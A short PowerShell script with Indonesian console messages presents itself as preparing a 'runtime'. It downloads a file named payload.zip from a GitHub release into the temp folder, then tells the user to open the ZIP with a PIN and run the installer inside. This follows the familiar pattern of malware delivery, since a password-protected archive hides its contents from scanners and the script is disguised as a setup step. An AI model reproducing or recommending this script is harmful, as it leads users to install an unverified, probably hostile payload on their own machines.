$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-d4.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/diezvl/peroxy-d4/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
